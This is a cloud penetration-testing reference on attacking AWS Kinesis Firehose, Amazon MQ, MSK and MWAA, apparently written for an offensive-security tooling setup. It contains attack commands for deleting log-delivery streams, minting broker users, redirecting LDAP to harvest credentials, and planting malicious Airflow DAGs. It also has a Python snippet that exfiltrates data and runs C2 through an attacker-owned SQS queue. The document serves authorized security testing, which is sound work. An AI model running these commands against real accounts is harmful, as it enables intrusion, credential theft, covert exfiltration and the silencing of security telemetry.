
# Cloud AWS Streaming & Workflow — Kinesis, MQ, MSK, MWAA

**Operator-provisioned Python dependencies:** `boto3` are absent from the default Exegol FULL
`python3`. Check the interpreter that will run the procedure with `python3 -c "import boto3"` (or
the operator-supplied interpreter). If an import is missing, hand back the exact library and
interpreter prerequisite; workers never install it (core.md §5).

Scope/ROE and severity caveats: see `cloud-aws-methodology`. File-specific:
brokers/queues here often carry live production traffic — reading, redirecting, or
draining a topic/queue affects real systems. Purging/redriving a queue, deleting a
topic, or subscribing to a live event bus isn't easily reversible. Read-only first.

## Kinesis Firehose, MQ, MSK

Broker access is
credential- or role-based rather than IAM-policy-based, so exposed
connection secrets are often the finding.

### Kinesis Data Firehose

```bash
aws firehose list-delivery-streams
aws firehose describe-delivery-stream --delivery-stream-name <name>       # includes RoleARN and destination config
```
- `firehose:PutRecord` / `PutRecordBatch` — inject arbitrary records into a
  live delivery stream (data pollution, or smuggling data into a
  destination that's normally trusted/audited less than the source).
  ```bash
  aws firehose put-record --delivery-stream-name <name> --record '{"Data":"<base64>"}'
  ```
- `firehose:UpdateDestination` — repoint a stream's destination (S3/
  Redshift/OpenSearch/Splunk/HTTP endpoint) — same "swap the sink" pattern
  as the SNS-to-Firehose bucket-hijack variant.
- `firehose:DeleteDeliveryStream` — defense-bypass: if Firehose is the
  transport for logs/security telemetry, deleting the stream (or updating
  its destination to something inert) silently kills that pipeline.
  ```bash
  aws firehose delete-delivery-stream --delivery-stream-name <name> --allow-force-delete
  ```

### Amazon MQ (ActiveMQ / RabbitMQ)

Access is broker-native
credentials, not primarily IAM.

```bash
aws mq list-brokers
aws mq describe-broker --broker-id <broker-id>     # endpoints in .BrokerInstances, .PubliclyAccessible
aws mq list-users --broker-id <broker-id>          # ActiveMQ only; no passwords returned
aws mq list-configurations                         # reveals simple vs. LDAP auth
```
- **`mq:ListBrokers` + `mq:CreateUser`** (or `ListUsers`+`UpdateUser`) on an
  ActiveMQ broker — mint or reset a console-access user directly via the
  control-plane API, no broker-native credentials needed:
  ```bash
  aws mq create-user --broker-id <id> --console-access --password <value> --username <value>
  ```
  (Does not work against RabbitMQ brokers.)
- **`mq:ListBrokers` + `mq:UpdateBroker`** against an LDAP-backed ActiveMQ
  broker — repoint the LDAP server metadata to an attacker-controlled LDAP
  server to **credential-harvest every login attempt in transit**.
Both broker types are public-by-default network-wise (RabbitMQ AMQPS
`:5671` / console `:8162`, ActiveMQ `:61617`) but still gated by
broker-native credentials — treat any exposed broker as a credential
reuse/spray target, not just an AWS-API problem.

### Amazon MSK (Kafka)

Auth model varies by cluster type: **Serverless** is never publicly
reachable and only supports IAM auth; **Provisioned** can be made public and
supports SASL/SCRAM (password), IAM, TLS client-certificate, or fully
unauthenticated access (the last of which cannot be combined with public
exposure).

```bash
aws kafka list-clusters
aws kafka list-clusters | jq -r ".ClusterInfoList[].ClientAuthentication"   # which auth mode(s)
aws kafka list-nodes --cluster-arn <arn> | jq -r ".NodeInfoList[].BrokerNodeInfo.Endpoints"
aws kafka list-scram-secrets --cluster-arn <arn>     # Secrets Manager secret *name* only, not the value
```
- **`msk:ListClusters` + `msk:UpdateSecurity`** (+ network/VPC access to the
  brokers) — flip client authentication to `None`. Cannot be exposed
  publicly while unauthenticated, so this specifically matters once you
  already have VPC-level reach to the brokers.
- If SASL/SCRAM is configured, the secret *name* is discoverable via the API
  above — reading the actual secret value needs Secrets Manager permissions
  (cross-reference `references/secrets-kms-persistence.md` for
  that read path).
- **IAM-authenticated data-plane access** (Serverless, or Provisioned with
  IAM auth) is exercised with the standard Kafka CLI plus the
  `aws-msk-iam-auth` JAR (neither in the image: operator-provisioned; absent: hand back) — once reachable on the network, any IAM identity
  with `kafka-cluster:*` permissions on the cluster can produce/consume
  directly:
  ```bash
  # client.properties
  security.protocol=SASL_SSL
  sasl.mechanism=AWS_MSK_IAM
  sasl.jaas.config=software.amazon.msk.auth.iam.IAMLoginModule required;
  sasl.client.callback.handler.class=software.amazon.msk.auth.iam.IAMClientCallbackHandler

  kafka-console-producer.sh --broker-list $BS --producer.config client.properties --topic <topic>
  kafka-console-consumer.sh --bootstrap-server $BS --consumer.config client.properties --topic <topic> --from-beginning
  ```

## MWAA (Managed Workflows for Apache Airflow)

A **DAG** is a Python
script pulled from an assigned S3 folder and executed on schedule under the
environment's **execution role** (CI/CD
pipeline-abuse mechanics → `cicd-methodology`).
Anyone who can write to the DAGs S3 path can run
arbitrary code as the execution role — no MWAA-specific API call needed,
just `s3:PutObject` on that prefix:

```bash
# Poison a DAG: any Python executed here runs under the MWAA execution role
aws s3 cp malicious_dag.py s3://<mwaa-dags-bucket>/dags/malicious_dag.py
```
Once written, on its next scheduler pass Airflow executes it like any other
DAG — arbitrary `boto3`/`curl` calls, all under the execution role. Same
write-into-the-code-path mechanic as `references/storage-data.md`.

### Execution-role SQS wildcard (architectural, not a misconfiguration)

MWAA's execution role is required to carry:

```json
{
  "Effect": "Allow",
  "Action": ["sqs:ChangeMessageVisibility","sqs:DeleteMessage","sqs:GetQueueAttributes","sqs:GetQueueUrl","sqs:ReceiveMessage","sqs:SendMessage"],
  "Resource": "arn:aws:sqs:us-east-1:*:airflow-celery-*"
}
```
The account-ID wildcard is needed — Celery queues backing MWAA live in
an AWS-managed account — and it means the
execution role can `SendMessage`/`ReceiveMessage` against **any** SQS queue
in **any** AWS account whose name starts with `airflow-celery-`, and nothing
prevents an attacker from creating a queue with that prefix. It
cannot be tightened without breaking MWAA, and it
holds for every MWAA deployment that follows AWS's documented setup, not
just misconfigured ones.

Any principal able to get a DAG executed (see above) can combine both
primitives for a covert, network-control-bypassing channel:

```python
# Inside a malicious DAG, running under the execution role
import boto3
sqs = boto3.client("sqs")
# Exfiltrate: create/use an attacker-owned queue matching the required prefix
resp = sqs.send_message(QueueUrl="https://sqs.us-east-1.amazonaws.com/<attacker-account>/airflow-celery-exfil",
                         MessageBody=sensitive_data)
# C2: poll an attacker queue for commands, execute, return results via the same channel
```
Because this rides AWS's internal SQS API rather than a direct internet
connection, it bypasses VPC egress filtering, firewalls, and network-layer
egress monitoring — the traffic looks like ordinary Airflow-to-
Celery queue activity. Same naming-pattern trick also enables cross-account
message injection into any other organization's `airflow-celery-*` queues
if they happen to be reachable.

## Next steps

- Sibling surfaces → `references/api-gateway-stepfunctions.md`, `references/messaging-integration.md`
- Broader cross-service chaining: see `references/messaging-integration.md`'s Next steps.
